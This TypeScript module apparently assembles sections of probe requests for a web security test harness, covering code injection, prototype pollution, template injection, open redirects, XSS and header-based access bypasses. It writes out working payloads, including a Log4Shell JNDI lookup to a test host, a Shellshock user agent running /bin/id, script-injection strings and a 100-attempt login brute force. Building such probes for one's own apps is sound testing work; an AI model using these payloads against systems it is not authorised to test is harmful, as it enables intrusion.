import {
  type Attempt,
  addresses,
  commands,
  files,
  get,
  header,
  looking,
  mongo,
  post,
  q,
  sql,
} from './attempts.ts';
import { later } from './later.ts';
import { next } from './next.ts';

const code: Attempt[] = [
  get('`?sum=7*7` in a `new Function()` of the app', '/calc?sum=7*7', /49/),
  get(
    '`?sum=process.version` in a `new Function()` of the app',
    '/calc?sum=process.version',
    /^v\d/,
  ),
  post('`{"__proto__":{"admin":true}}`', '/profile', '{"__proto__":{"admin":true}}', /everybody/),
  post(
    '`{"constructor":{"prototype":…}}`',
    '/profile',
    { constructor: { prototype: { admin: 1 } } },
    /everybody/,
  ),
  get('`?__proto__[admin]=1`', '/?__proto__[admin]=1'),
  get('`?name={{7*7}}`', `/hello?name=${q('{{7*7}}')}`),
  header(`\`${'$'}{jndi:ldap://…}\` as user agent`, {
    'user-agent': `${'$'}{jndi:ldap://x.test/a}`,
  }),
  header('`() { :; };` as user agent', { 'user-agent': '() { :; }; /bin/id' }),
];

const pages: Attempt[] = [
  get(
    '`?name=<script>alert(1)</script>`',
    `/hello?name=${q('<script>alert(1)</script>')}`,
    /<script>/,
  ),
  get('`?name=<img src=x onerror=…>`', `/hello?name=${q('<img src=x onerror=alert(1)>')}`, /<img/),
  get('`?to=https://evil.test`', '/go?to=https://evil.test', /evil\.test/),
  get('`?to=//evil.test`', '/go?to=//evil.test', /evil\.test/),
  get('`?to=/%0d%0aSet-Cookie:…`', '/go?to=/%0d%0aSet-Cookie:a=b'),
];

const access: Attempt[] = [
  get('`/invoices/2`, that of somebody else', '/invoices/2', /bob/),
  {
    ...post(
      'a password tried 100 times',
      '/login',
      { name: 'ann', password: 'ann-secret' },
      /welcome/,
    ),
    times: 100,
  },
  header('`x-forwarded-for: 127.0.0.1`', { 'x-forwarded-for': '127.0.0.1' }),
  header('`x-original-url: /admin`', { 'x-original-url': '/admin' }),
  header('`x-middleware-subrequest`', { 'x-middleware-subrequest': 'middleware' }),
  header('`x-http-method-override: DELETE`', { 'x-http-method-override': 'DELETE' }),
  header('`host: evil.test`', { host: 'evil.test' }),
  header('`user-agent: sqlmap/1.8`', { 'user-agent': 'sqlmap/1.8' }),
  header('`user-agent: Nikto`', { 'user-agent': 'Mozilla/5.00 (Nikto/2.1.6)' }),
  header('no user agent', {}),
];

const shapes: Attempt[] = [
  get('a value of 12,000 letters', `/search?q=${'a'.repeat(12_000)}`),
  get('an empty value', '/user?id='),
  get('no value', '/user'),
  get('the same name twice', '/user?id=1&id=2'),
  get('a name with a null byte', '/?a%00b=1'),
  get('a broken escape', '/?a=%zz'),
  get('`?id=-1`', '/user?id=-1'),
  get('`?id=NaN`', '/user?id=NaN'),
  get('an emoji', `/search?q=${q('🙂')}`),
  { ...get('`TRACE /`', '/'), method: 'TRACE' },
  { ...get('`OPTIONS /`', '/'), method: 'OPTIONS' },
  { ...get('`PROPFIND /`', '/'), method: 'PROPFIND' },
  post('JSON that does not parse', '/profile', '{"a":'),
  post('a list where an object is expected', '/profile', [1, 2, 3]),
];

export const SECTIONS: ReadonlyArray<[title: string, attempts: readonly Attempt[]]> = [
  ['Looking around', looking],
  ['SQL', sql],
  ['MongoDB', mongo],
  ['Files', files],
  ['Commands', commands],
  ['Addresses', addresses],
  ['Code and objects', code],
  ['Pages', pages],
  ['Access and headers', access],
  ['Odd shapes', shapes],
  ['The same holes through other doors', later],
  ['What an app trusts because it was sent', next],
];
